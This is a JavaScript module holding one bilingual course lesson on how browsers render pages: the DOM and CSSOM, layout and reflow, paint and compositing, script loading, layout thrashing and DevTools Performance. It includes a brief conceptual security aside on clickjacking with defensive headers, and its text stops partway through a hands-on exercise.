/**
 * WED201c — chương 7 (bài MỚI đi sâu). SINH bởi ghep.mjs (scratchpad agy-a-WED201c) 2026-12-05T20:44.
 * Soạn: Gemini (Antigravity) theo BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200) · soát kiến thức Claude Sonnet 5.5 (agy).
 * Sửa ở out/ của làn rồi ghép lại — đừng sửa tay. GIỮ slug (seed neo bằng slug).
 */
export default {
  vao: 6,
  lessons: [
    {
      title: "A.2 — How the browser paints a page: rendering path, reflow and repaint|||A.2 — Trình duyệt vẽ trang thế nào: đường render, reflow và repaint",
      slug: "wed201c-d7-2-trinh-duyet-ve",
      type: "DOCUMENT",
      isFreePreview: true,
      description: "Hiểu dây chuyền HTML→DOM, CSSOM, render tree, layout, paint, composite; vì sao CSS/JS chặn render, reflow/repaint, vì sao animate transform/opacity, và đọc DevTools Performance.",
      content: `
<div class="ml-en">
<span class="eyebrow">WED201c · Advanced · Lesson A.2 · How the browser paints a page</span>
<h2>The browser paints a page through a six-step assembly line — understand it and you can tell why a page janks and fix it</h2>
<p class="lead">You write HTML, CSS and JavaScript; the <strong>browser</strong> is what turns them into pixels. This lesson opens that black box: HTML → DOM, CSS → CSSOM, render tree, layout, paint, composite. When you finish you can explain why a misplaced script leaves a blank page, why animating <code>left</code> stutters while animating <code>transform</code> is smooth, and you can read a DevTools Performance recording at an introductory level.</p>

<h3>Where this lesson sits in the course (and why it is worth it)</h3>
<p>The basic idea ("the browser reads HTML and builds the page") belongs to <strong>MOOC 1 – Module 1 "How it works", session 1</strong>, which you met in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-5-web-chay-the-nao">lesson 1.5</a>. Transitions and transforms belong to <strong>MOOC 2 – Module 4, session 5</strong> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-9-vi-tri-hieu-ung">lesson 2.9</a>). Reflow/repaint, compositing, script/CSS loading order and DevTools Performance go <strong>beyond the syllabus</strong>: the syllabus teaches you to WRITE pages; this lesson teaches you why a correct page can still be slow.</p>
<p>Three real situations you will meet:</p>
<ul>
<li><strong>SWP391 team project</strong>: a menu sliding in from the left stutters on a teammate's older phone. The cause is usually the property being animated, not "a weak phone".</li>
<li><strong>OJT at a company</strong>: a reviewer writes on your pull request "don't animate <code>top/left/width</code>, use <code>transform</code>". You need to understand it, not just comply.</li>
<li><strong>A real site such as cuongthai.com</strong>: images without declared sizes make text jump down when they finish loading; a script placed in <code>&lt;head&gt;</code> keeps the page blank longer than necessary.</li>
</ul>
<div class="callout ok">This lesson does <strong>not</strong> repeat how to draw a DOM tree (see <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-6-dom-ngu-nghia">lesson 1.6</a>), the box model (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-7-box-model">lesson 2.7</a>) or the <code>defer/async</code> syntax (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-5-js-nen-tang">lesson 3.5</a>). It joins those pieces into ONE picture that runs over time. For a deeper look at the internals: Courses track, <a href="/courses/web-foundations/learn?lessonSlug=wf-15-1-rendering-pipeline">web-foundations lesson 15.1 — From HTML to pixels</a>.</div>

<h3>The big picture: a six-step assembly line from HTML text to pixels</h3>
<p>An everyday analogy: you hire a carpenter to build furniture. The <strong>blueprint</strong> is HTML (what exists, what sits inside what). The <strong>materials list and paint colours</strong> are CSS. The carpenter merges them into a <strong>list of items that really must be built</strong> (a cabinet crossed off the list is skipped). Then <strong>measures</strong> each piece (size, position). Then <strong>paints</strong>. Finally <strong>stacks transparent glass sheets</strong> — each sheet holds part of the picture — to get the finished scene. To move a cabinet, you only slide the glass sheet that holds it; no repainting. Keep this "glass sheet" image in mind: it is exactly why <code>transform</code> is smooth.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">HTML → DOM</span><span class="lz-d">Parse the HTML text into a tree of DOM nodes in RAM.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">CSS → CSSOM</span><span class="lz-d">Parse CSS into the CSSOM rule tree; work out the final style of every element.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Render tree</span><span class="lz-d">Combine the DOM with styles, keeping only elements that will be drawn.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Layout</span><span class="lz-d">Compute the position and size (in px) of every box.</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">Paint</span><span class="lz-d">Produce pixels for text, backgrounds, borders, shadows and images of each layer.</span></div>
<div class="lz-step"><span class="lz-k">Step 6</span><span class="lz-t">Composite</span><span class="lz-d">Stack the layers in the right order and put them on screen.</span></div>
</div>
<p>You will meet the words <strong>reflow</strong> and <strong>repaint</strong> everywhere: <em>reflow</em> = redoing step 4 (layout) and its consequences; <em>repaint</em> = redoing step 5 (paint). In Chrome DevTools step 4 is labelled <strong>Layout</strong>; many articles call it reflow. Two names, one job.</p>
<div class="callout warn">This is a <strong>conceptual model</strong>. Real browsers split it finer (a separate style step, pre-paint, raster, layer creation…) and the step names differ between Chrome, Firefox and Safari. But the big order "DOM + CSSOM → layout → paint → composite" holds for every browser and is enough to explain every phenomenon in this lesson.</div>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Composite</span><span class="lz-v">Cheapest: only re-stack layers that are already painted (usually done by the GPU — graphics processor).</span></div>
<div class="lz-layer"><span class="lz-k">Paint</span><span class="lz-v">Medium: redraw the pixels of a region; compositing still follows.</span></div>
<div class="lz-layer"><span class="lz-k">Layout</span><span class="lz-v">Most expensive: recompute the geometry of a group of boxes, then repaint, then re-composite.</span></div>
</div>
<p>The golden rule of the whole lesson is in the picture above: <strong>the property you change decides which level the pipeline restarts from — and the higher the level (layout), the more work.</strong></p>

<h3>Steps 1–2: HTML becomes the DOM, CSS becomes the CSSOM</h3>
<p>In <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-5-web-chay-the-nao">lesson 1.5</a> you learned: bytes → characters → tokens → nodes → DOM tree. Two new things are worth remembering:</p>
<ul>
<li><strong>HTML is parsed as a stream</strong>: as bytes arrive, the browser builds the DOM up to that point; it does not wait for the whole file. That is why a long page can appear gradually from the top.</li>
<li><strong>CSS is different: the CSSOM (CSS Object Model) must be complete before it can be used.</strong> Reason: a rule written later can OVERRIDE a rule written earlier (the cascade, see <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-6-selector-specificity">lesson 2.6</a>). If the browser painted after reading half of a CSS file, users would see the page "jump" to another look when the second half arrived. So the browser waits — that is the origin of <em>render-blocking CSS</em> later in this lesson.</li>
</ul>
<p>Once the DOM and CSSOM exist, the browser <strong>computes the final style (computed style)</strong> of each element: resolves the cascade and inheritance and converts <code>em/rem</code> into px. Percentages (<code>%</code>) and <code>vw</code> have to wait: they only become px at the layout step, once the box sizes are known. The <em>Computed</em> tab in DevTools that you used in lessons 2.6–2.7 shows exactly this result.</p>
<p>To "see" step 1, here is a toy parser (about 25 lines; real browsers are far more complex but the idea is identical): it reads one tag at a time, uses a <em>stack</em> to remember "which tag am I inside", and prints the tree:</p>
<pre><code class="language-javascript">// Core of the toy parser (full file: 01-toy-dom.mjs)
const stack = [root];
for (const tok of html.match(re)) {
  const top = stack[stack.length - 1];
  if (tok.startsWith('&lt;/')) {
    stack.pop();                         // closing tag: go back to the parent
  } else if (tok.startsWith('&lt;')) {
    const node = { name, children: [] }; // opening tag: create a child node
    top.children.push(node);
    if (!VOID.has(name)) stack.push(node);
  } else {
    top.children.push({ name: '#text', text: tok.trim() });
  }
}</code></pre>
<p>Run on a small page with a <code>&lt;head&gt;</code> and a <code>&lt;body&gt;</code> (indentation = parent–child relation):</p>
<div class="out">#document
  html
    head
      meta
      title
        "CLB Code"
    body
      h1
        "Xin chao"
      p.note
        "Hoc"
        strong
          "web"
        "vui"
      p.secret
        "An di"
Tong so nut trong cay DOM: 15</div>
<p>Notice <code>#text</code>: every piece of text is also a DOM node. And <code>strong</code> sits INSIDE <code>p.note</code>, so <code>strong</code> is a grandchild of body and the word "web" is a great-grandchild (three levels below body) — just as you drew trees in lesson 1.6.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "View Source" and the Elements tab are not the same.</strong> View Source (Ctrl+U) shows the HTML text the server sent. The DevTools Elements tab shows the <em>current DOM</em>, after the parser's error repair and after JavaScript has changed it. When a page looks different from the file you wrote, look at Elements, not at the file. The question "what does the browser use to paint" has the answer DOM + CSSOM, not "the HTML text".</p></div>

<h3>Step 3: the render tree — keep only what will be drawn</h3>
<p>The <strong>render tree</strong> = the DOM + styles, <em>minus nodes that produce no box</em>. Examples that do not enter the render tree: <code>&lt;head&gt;</code>, <code>&lt;meta&gt;</code>, <code>&lt;title&gt;</code>, <code>&lt;script&gt;</code> (the browser's built-in stylesheet sets them to <code>display: none</code>) and every element you set to <code>display: none</code> — including all its descendants. Conversely, <strong>boxes created by <code>::before</code>/<code>::after</code> are in the render tree even though they are not in the DOM</strong> (see <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-9-vi-tri-hieu-ung">lesson 2.9</a>).</p>
<p>The small model below builds a render tree from a DOM with four <code>&lt;p&gt;</code> elements: three hidden in three different ways and one normal paragraph for comparison (full file: <code>02-render-tree.mjs</code>):</p>
<pre><code class="language-javascript">function build(n, depth = 0) {
  const s = styleOf(n);               // style computed from the "CSSOM"
  if (s.display === 'none') {         // display:none =&gt; drop the whole subtree
    dropped.push(name);
    return;
  }
  kept.push(name);                    // everything else enters the render tree
  n.children.forEach((c) =&gt; build(c, depth + 1));
}</code></pre>
<div class="out">RENDER TREE:
html
  body
    h1.tieude
    p.tang-hinh  (chiem cho, khong ve)
    p.trong-suot  (chiem cho, ve trong suot)
    p.thuong
Bi bo (display:none): head, p.an-hoan-toan
So nut: DOM = 10, render tree = 6</div>
<p>Three ways of "hiding" give three very different results. Memorise this table: it is both an exam trap and an everyday bug:</p>
<table>
<thead><tr><th>Way of hiding</th><th>In the render tree?</th><th>Still takes space?</th><th>Still receives clicks?</th><th>Screen reader</th></tr></thead>
<tbody>
<tr><td><code>display: none</code></td><td>No</td><td>No (layout treats it as nonexistent)</td><td>No</td><td>Skipped</td></tr>
<tr><td><code>visibility: hidden</code></td><td>Yes</td><td>Yes (an empty gap remains)</td><td>No</td><td>Skipped</td></tr>
<tr><td><code>opacity: 0</code></td><td>Yes</td><td>Yes</td><td><strong>YES</strong></td><td>Still read</td></tr>
</tbody>
</table>
<p>An important consequence: changing <code>display</code> re-runs layout (a box appears/disappears and pushes other boxes), while changing <code>opacity</code> does not touch layout. That is why a "fade out" is cheaper than "shrink until gone". For screen readers and accessibility see <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-8-tro-nang-xuat-ban">lesson 1.8</a>.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — thinking <code>opacity: 0</code> means "fully hidden".</strong> The box is still there, still catches clicks, is still read by screen readers, and keyboard users can still Tab into it if it is a link/button. To hide something for everyone use <code>display: none</code> (or the <code>hidden</code> attribute). The "Attacker's corner" below shows what happens when this is misunderstood.</p></div>

<h3>Step 4: layout (reflow) — measuring every box</h3>
<p><strong>Layout</strong> answers: "how wide in px, how tall in px, and at which coordinates is each box?" It uses the viewport size, the box model (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-7-box-model">lesson 2.7</a>), <code>display</code>, <code>position</code>, flex/grid, font size and the real content (a longer paragraph is taller). Relative units such as <code>%</code>, <code>vw</code>, <code>em</code> only become px at this step.</p>
<p>Layout runs once when the page opens and runs again (<strong>reflow</strong>) whenever geometry may have changed:</p>
<ul>
<li>changing <code>width, height, margin, padding, border, font-size, display, position, top/left</code>…;</li>
<li>adding / removing / changing the text of an element in the DOM;</li>
<li>resizing the window, rotating a phone screen, a scrollbar appearing;</li>
<li>an image finishing loading when its <code>&lt;img&gt;</code> has no <code>width/height</code> (the box goes from 0 to its real size), or a web font finishing loading and changing text width;</li>
<li><strong>reading</strong> certain geometry properties right after writing styles — "layout thrashing", covered in its own section below.</li>
</ul>
<p>Why is layout expensive? Box geometry is <em>interdependent</em>. One extra line in a paragraph pushes everything below it down; a wider parent widens its children. The browser must recompute the whole affected branch, sometimes the whole page. Browsers do optimise (only recompute the "dirty" region), but you should not count on it.</p>
<div class="callout ok"><strong>Quick memory trick:</strong> ask "does this change alter the size / position of THIS box or ANOTHER box?" Yes ⇒ layout. No, but it looks different (colour, shadow) ⇒ paint only. Only moving / scaling / fading <em>the whole already-painted box</em> ⇒ composite only.</div>

<h3>Steps 5–6: paint (repaint) and composite — paint, then stack the layers</h3>
<p><strong>Paint</strong>: the browser walks the boxes in stacking order (background → border → content…, related to stacking contexts in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-9-vi-tri-hieu-ung">lesson 2.9</a>) and produces pixels. A page is usually split into several <strong>layers</strong> — like the glass sheets in the analogy. Elements with a running <code>transform/opacity</code> animation, <code>will-change: transform</code>, video and so on are typically promoted to their own layer.</p>
<p><strong>Composite</strong>: the already-painted layers are stacked in the right order, each layer's <code>transform</code> and <code>opacity</code> are applied, and the result goes on screen. This runs on a separate thread (the compositor thread), usually using the GPU, and <strong>does not wait for the main thread</strong> — the thread that runs your JavaScript, parsing, style and layout.</p>
<p>The table below (a common rule on Chromium — right for the usual case; details can differ a little between browsers) shows from which step the pipeline restarts when you change a property:</p>
<pre><code class="language-javascript">const STAGES = ['Layout', 'Paint', 'Composite'];
const TRIGGER = {
  'width': 'Layout', 'left': 'Layout', 'margin': 'Layout',
  'background-color': 'Paint', 'box-shadow': 'Paint',
  'transform': 'Composite', 'opacity': 'Composite',
};
// changing a property re-runs from that step TO THE END
const stagesFor = (p) =&gt; STAGES.slice(STAGES.indexOf(TRIGGER[p]));</code></pre>
<div class="out">thuoc tinh        chay lai cac buoc
width             Layout -&gt; Paint -&gt; Composite
height            Layout -&gt; Paint -&gt; Composite
margin            Layout -&gt; Paint -&gt; Composite
padding           Layout -&gt; Paint -&gt; Composite
top               Layout -&gt; Paint -&gt; Composite
left              Layout -&gt; Paint -&gt; Composite
font-size         Layout -&gt; Paint -&gt; Composite
display           Layout -&gt; Paint -&gt; Composite
color             Paint -&gt; Composite
background-color  Paint -&gt; Composite
box-shadow        Paint -&gt; Composite
border-radius     Paint -&gt; Composite
visibility        Paint -&gt; Composite
outline           Paint -&gt; Composite
transform         Composite
opacity           Composite
Chi can Composite (re nhat): transform, opacity</div>
<p>Reading the result: <code>left</code> and <code>width</code> drag in three steps; <code>background-color</code> two; <code>transform</code> and <code>opacity</code> just one. That is the answer to "why animate transform/opacity" — details in its own section below.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — thinking <code>transform</code> "takes space" like a layout property.</strong> <code>transform: translateX(200px)</code> only moves the box's drawing; its old place in the layout is KEPT and surrounding boxes are not pushed. That is why it is cheap, and also why you must not use it to "expand" a block and push content below it down (that needs layout, for example an accordion — accept the higher cost).</p></div>

<h3>How long is one frame? The 16.67 ms budget</h3>
<p>A screen refreshes many times per second, for example 60 times (60 Hz). Each time, the browser wants a fresh <strong>frame</strong>. If a frame finishes late, users see <strong>jank</strong> (stutter). A simple division gives the "time budget":</p>
<pre><code class="language-javascript">for (const hz of [30, 60, 90, 120, 144]) {
  console.log(hz + ' frames/second =&gt; each frame has ' + (1000 / hz).toFixed(2) + ' ms');
}
const costPerFrame = 40;   // suppose heavy JS + layout takes 40 ms
console.log('at most ' + Math.floor(1000 / costPerFrame) + ' frames/second');</code></pre>
<div class="out"> 30 khung/giay  =&gt;  moi khung co 33.33 ms
 60 khung/giay  =&gt;  moi khung co 16.67 ms
 90 khung/giay  =&gt;  moi khung co 11.11 ms
120 khung/giay  =&gt;  moi khung co 8.33 ms
144 khung/giay  =&gt;  moi khung co 6.94 ms
Neu moi khung ton 40 ms =&gt; toi da 25 khung/giay (giat)</div>
<p>At 60 Hz you have under 17 ms for the <em>entire</em> work of a frame — and your JavaScript is only part of it, because the browser must also run style, layout, paint and composite. One frame, in order (matching how the HTML specification describes the "update the rendering" step):</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Events + JS</span><span class="lz-d">Click, scroll, timers… your handlers run on the main thread.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">requestAnimationFrame</span><span class="lz-d">Animation callbacks run right before this frame is drawn.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Style + Layout</span><span class="lz-d">Recompute styles and geometry if anything is "dirty".</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Paint</span><span class="lz-d">Redraw the regions that need it.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Composite</span><span class="lz-d">Stack layers and show them on screen.</span></div>
</div>
<p>Consequence: if your JavaScript runs for 200 ms straight, <strong>no later step can run</strong> — the page freezes and clicks get no response (this is also what the INP metric — Interaction to Next Paint, the delay from the moment a user clicks until they see a response on screen — measures in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-4-seo-hieu-nang">lesson A.4</a>). Only work that lives entirely in the compositor (transform/opacity) can still run during that time.</p>

<h3>CSS and JavaScript can block rendering: why is the page blank?</h3>
<p>Three rules, to remember like three road signs:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">CSS is render-blocking</div><div class="lz-nsub">The browser paints nothing until the "blocking" stylesheets are downloaded and turned into the CSSOM — to avoid showing an unstyled page that then jumps to a styled one. Every <code>&lt;link rel="stylesheet"&gt;</code> blocks, unless it has a <code>media</code> value that does not match the current screen (for example <code>media="print"</code>).</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">JS is parser-blocking</div><div class="lz-nsub">On meeting a plain <code>&lt;script&gt;</code> (no <code>defer/async</code>, not <code>type="module"</code>) the parser STOPS: it downloads (if there is a src) and runs the script before parsing on. Reason: a script may modify the DOM being built (for example <code>document.write</code>).</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">CSS also blocks the JS after it</div><div class="lz-nsub">A script placed after a stylesheet that has not finished loading must wait, because the script may ask for an element's style (for example <code>getComputedStyle</code>) and the answer has to be correct.</div></div></div>
</div>
<p>Ways to load a script, viewed from "does it block the parser?":</p>
<table>
<thead><tr><th>Syntax</th><th>Download</th><th>Runs when</th><th>Order</th></tr></thead>
<tbody>
<tr><td>plain <code>&lt;script src&gt;</code></td><td>Blocks the parser</td><td>As soon as downloaded, in the middle of parsing</td><td>Written order</td></tr>
<tr><td><code>&lt;script defer src&gt;</code></td><td>In parallel with parsing</td><td>After parsing finishes, before <code>DOMContentLoaded</code></td><td>Written order</td></tr>
<tr><td><code>&lt;script async src&gt;</code></td><td>In parallel with parsing</td><td>As soon as downloaded (may interrupt parsing)</td><td>NOT guaranteed</td></tr>
<tr><td><code>&lt;script type="module"&gt;</code></td><td>In parallel with parsing</td><td>Like <code>defer</code> by default</td><td>Written order</td></tr>
</tbody>
</table>
<p>The recommended form for an ordinary page (your script touches the DOM): put it in <code>&lt;head&gt;</code> with <code>defer</code> — fetched early without blocking:</p>
<pre><code class="language-html">&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;title&gt;My page&lt;/title&gt;
  &lt;link rel="stylesheet" href="style.css"&gt;             &lt;!-- needed to paint: blocking is accepted --&gt;
  &lt;link rel="stylesheet" href="in.css" media="print"&gt;  &lt;!-- does not block the screen --&gt;
  &lt;script defer src="app.js"&gt;&lt;/script&gt;                 &lt;!-- downloads in parallel, runs after parsing --&gt;
&lt;/head&gt;</code></pre>
<p>Browsers also have a "look-ahead helper" called the <strong>preload scanner</strong>: while the parser is blocked by a script, it skims the HTML further down to start downloading images, CSS and scripts that will be needed. So one blocking script does not stop all downloading, but BUILDING the DOM still stands still.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — <code>defer</code> does nothing for inline scripts.</strong> With <code>&lt;script defer&gt;…code…&lt;/script&gt;</code> and no <code>src</code>, <code>defer</code> is ignored and the code runs immediately in the middle of parsing. (A <code>type="module"</code> script is deferred even when inline.) To postpone your own code: move it into a <code>.js</code> file and use <code>defer src</code>, or wrap it in a <code>DOMContentLoaded</code> event.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — <code>@import</code> in CSS lengthens the download chain.</strong> With <code>@import url(b.css)</code> the browser only learns it needs <code>b.css</code> after it has downloaded and read the file containing the import; the two files load one after the other instead of in parallel. Use two separate <code>&lt;link&gt;</code> tags (or merge the files) and the browser sees both at once.</p></div>

<h3>Chained reflow: "layout thrashing" — interleaving reads and writes</h3>
<p>Normally, when you change styles, the browser <strong>batches them and lays out once</strong> before the next frame. But if JavaScript <em>asks</em> for a geometry value in between (for example <code>el.offsetWidth</code>, <code>el.offsetHeight</code>, <code>el.getBoundingClientRect()</code>, <code>el.clientHeight</code>, <code>el.scrollTop</code>, or <code>getComputedStyle(el)</code> for a geometry property), the browser must lay out RIGHT NOW to answer correctly. This is a <strong>forced synchronous layout</strong>. Doing it in a loop, alternating write–read–write–read, is called <strong>layout thrashing</strong>.</p>
<p>Here is a modelled version: a fake page has a "dirty" flag; a write sets it; a read while dirty must lay out immediately. Count the layouts of two coding styles with 100 elements:</p>
<pre><code class="language-javascript">// WRONG: interleaved read-write
for (let i = 0; i &lt; N; i++) { const w = bad.read(i); bad.write(i, w + 10); }

// RIGHT: batch the reads first, then the writes
const widths = [];
for (let i = 0; i &lt; N; i++) widths.push(good.read(i));
for (let i = 0; i &lt; N; i++) good.write(i, widths[i] + 10);</code></pre>
<div class="out">So phan tu: 100
Xen ke doc-ghi : so lan layout = 100
Gom doc, roi ghi: so lan layout = 1
Ket qua cuoi giong nhau: true</div>
<p>The final result is identical, but the number of layouts is 100 versus 1. This model only <em>counts</em>; it does not measure time. In the "Hands-on, step by step" section you will measure for real in the browser. The cure is always: <strong>read everything first, write everything after</strong>; or use <code>requestAnimationFrame</code> to write at the start of a frame; or build the whole piece of DOM in a <code>DocumentFragment</code> or a string and insert it once.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — a loop that appends items to a list and reads the height on each pass.</strong> Each <code>append</code> makes layout dirty, each read of <code>offsetHeight</code> forces layout again: n items become n layouts. Do not measure inside the loop; insert the entire list, then read once.</p></div>

<h3>Why animate <code>transform</code> and <code>opacity</code> but not <code>left/top/width</code>?</h3>
<p>Put everything above together:</p>
<ul>
<li>Animating <code>left</code>: <strong>every frame</strong> the browser must style → <strong>layout</strong> → paint → composite, largely on the main thread. If the main thread is busy elsewhere, the animation stalls.</li>
<li>Animating <code>transform</code> or <code>opacity</code>: the box is painted ONCE into its own layer; each frame the compositor only changes that layer's position / opacity. No layout, no repaint, and (on Chrome/Edge, for CSS animations/transitions) it can keep running even while the main thread is busy.</li>
</ul>
<pre><code class="language-css">/* SLOW: animating a layout property */
.menu { position: absolute; left: -260px; transition: left .3s; }
.menu.open { left: 0; }

/* FAST: animating transform (composite only) */
.menu { position: fixed; left: 0; transform: translateX(-260px); transition: transform .3s; }
.menu.open { transform: translateX(0); }

/* Respect users who turned on "reduce motion" */
@media (prefers-reduced-motion: reduce) { .menu { transition: none; } }</code></pre>
<table>
<thead><tr><th>You want to…</th><th>Do not animate</th><th>Animate</th></tr></thead>
<tbody>
<tr><td>Move an element</td><td><code>left</code>, <code>top</code>, <code>margin</code></td><td><code>transform: translate(x, y)</code></td></tr>
<tr><td>Grow / shrink on hover</td><td><code>width</code>, <code>height</code>, <code>font-size</code></td><td><code>transform: scale(1.05)</code></td></tr>
<tr><td>Fade in / out</td><td><code>height</code> to 0, <code>display</code> (cannot be animated)</td><td><code>opacity</code></td></tr>
<tr><td>Change colour on hover</td><td>—</td><td><code>background-color</code>, <code>color</code> (costs paint only, still acceptable)</td></tr>
</tbody>
</table>
<p>You can hint to the browser in advance with <code>will-change: transform</code> ("I am about to animate this, create the layer first"). But <strong>every layer costs memory</strong> (especially GPU memory), so set it only on elements that are really about to animate and remove it afterwards — sprinkling it on every element is counter-productive.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "using transform ends all jank".</strong> If you animate <code>transform</code> but in the same handler read <code>offsetWidth</code> or change <code>width</code>, you have pulled layout right back. And an animation driven by JavaScript (changing <code>style.transform</code> every frame with <code>setInterval</code>) still depends on the main thread; prefer CSS transitions/animations or <code>requestAnimationFrame</code>.</p></div>
<p>The basics of <code>transition</code> and <code>@keyframes</code> were covered in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-9-vi-tri-hieu-ung">lesson 2.9</a> (and <a href="/courses/web-foundations/learn?lessonSlug=wf-12-2-transition-animation">web-foundations lesson 12.2</a>); this lesson gives you the reason behind the advice.</p>

<h3>Attacker's corner: "visible" does not mean "safe"</h3>
<ul>
<li><strong>Clickjacking — a classic attack; OWASP points to Robert Hansen's paper that defined the term.</strong> The attacker embeds your real page (say, a money-transfer page) in a transparent <code>&lt;iframe&gt;</code> with <code>opacity: 0</code> laid over a fake "Claim your gift" button. The user thinks they click the gift button but actually click the button on the invisible iframe — exactly as in the table above: <code>opacity: 0</code> still receives clicks. <strong>Defence:</strong> the server sends a header that forbids embedding, for example <code>Content-Security-Policy: frame-ancestors 'self'</code> (or the older <code>X-Frame-Options: DENY</code>).</li>
<li><strong>Hiding with CSS does not hide a secret.</strong> Content with <code>display: none</code> is still in the HTML sent to everyone's machine; anyone who opens DevTools/View Source can read it. Never keep API keys, paid content or "admin only" content on the browser side and hide it with CSS/JS — permissions must be checked on the server.</li>
<li><strong>Browsing history guessed through CSS (2010).</strong> A web page used to be able to create links to many addresses and ask for their style (<code>:visited</code> painted differently) with <code>getComputedStyle</code> to learn which sites you had visited. On 31 March 2010 Mozilla published its fix on its security blog: when a page asks for the style of a link, Firefox answers with the "unvisited" values, and visited links may differ from unvisited ones only in colour. Lesson for developers: styling and layout are things a page can read back, so browsers must limit what they reveal.</li>
</ul>
<pre><code class="language-http">Content-Security-Policy: frame-ancestors 'self'
X-Frame-Options: DENY</code></pre>

<h3>DevTools Performance for beginners: see the pipeline with your own eyes</h3>
<p>Goal: replace "the page feels slow" with evidence. The DevTools interface changes with the Chrome version, so button names may differ slightly — look for the button with the same meaning.</p>
<ol>
<li>Open the page, press <code>F12</code> (or Ctrl+Shift+I / Cmd+Opt+I), choose the <strong>Performance</strong> tab.</li>
<li>Click the <strong>Record</strong> circle, interact (scroll, hover, open the menu) for a few seconds, click <strong>Stop</strong>. Or use the reload-and-record button to capture the whole page load.</li>
<li>Look at the <strong>Main</strong> track (the main thread): coloured blocks are work the browser did. Familiar colours: <strong>yellow = Scripting</strong> (JS), <strong>purple = Rendering</strong> (style, layout), <strong>green = Painting</strong> (paint, composite). Colours may change slightly with versions.</li>
<li>Click a <code>Layout</code> or <code>Recalculate Style</code> block to see details (how long it took). A warning such as "Forced reflow" means layout was forced, as in the thrashing section.</li>
<li>Look at the <strong>Frames</strong> track: dropped frames are usually marked in a different colour. The <strong>Summary</strong> tab below shows a pie chart of Loading / Scripting / Rendering / Painting / System / Idle: where your time goes.</li>
<li>The <strong>CPU throttling</strong> option (simulate a slower CPU, pick "4x slowdown") reveals problems that your fast machine hides.</li>
</ol>
<p>Add the <strong>Rendering</strong> panel (open with Ctrl+Shift+P / Cmd+Shift+P, type "Show Rendering"): turn on <strong>Paint flashing</strong> (regions that were just repainted flash green), <strong>Layout Shift Regions</strong> (regions whose layout moved), <strong>Layer borders</strong> (outlines of layers), <strong>Frame Rendering Stats</strong> (an FPS — frames per second — meter).</p>
<div class="callout ok">Short division of roles: Performance tells you <em>whether</em> there is a problem and <em>at which step</em>; the Rendering panel lets you <em>see</em> what is being repainted; Lighthouse (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-5-thu-nghiem-kiem-tra">lesson 4.5</a>) gives an overall score. Use all three; do not rely on just one.</div>

<h3>Hands-on, step by step: see the whole pipeline yourself</h3>
<p>Create a folder <code>bai-a2</code> and copy the sample files (or retype the snippets below) from the folder <code>chay/wed201c-d7-2-trinh-duyet-ve/</code>. Use Chrome or Edge, and open them with Live Server (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-5-web-chay-the-nao">lesson 1.5</a>) or by double-clicking the file.</p>

<p><strong>Step 1 — Three ways to "hide" (render tree).</strong> Open <code>01-render-tree.html</code>. Key code:</p>
<pre><code class="language-css">#a { display: none; }        /* box A */
#b { visibility: hidden; }   /* box B */
#c { opacity: 0; }           /* box C */</code></pre>
<p>You will see: A takes no space at all (its row keeps only the text label), B and C both leave a gap; only box D is visible. Click exactly where each box's gap is: the log reports "received at box C" for C, but at B's place it reports "NOT any box". In the DevTools Elements tab, hover <code>div#c</code>: a blue highlight appears over the gap (the box still exists); hover <code>div#a</code>: no highlight (there is no box).</p>

<p><strong>Step 2 — A script blocks the parser.</strong> Open <code>02-script-blocks.html</code>. In the <code>&lt;body&gt;</code> a plain script sits BETWEEN paragraph 2 and paragraph 3:</p>
<pre><code class="language-javascript">document.getElementById('kq').textContent =
  'Số thẻ &lt;p&gt; thấy được lúc này: ' + document.querySelectorAll('p').length;
// ... together with document.readyState, and asking whether #cuoi is visible yet</code></pre>
<p>Result on the page (verified with Chrome): <em>2 p elements seen</em>, <code>readyState</code> is <code>loading</code>, and <code>#cuoi</code> is <em>not yet seen</em> — even though the page has 4 <code>&lt;p&gt;</code> elements, because when the script runs the parser has only reached paragraph 2. Now open <code>02b-script-defer.html</code>: same content, but the script moved into the file <code>02b-script-defer.js</code> and loaded with <code>defer</code> in <code>&lt;head&gt;</code>:</p>
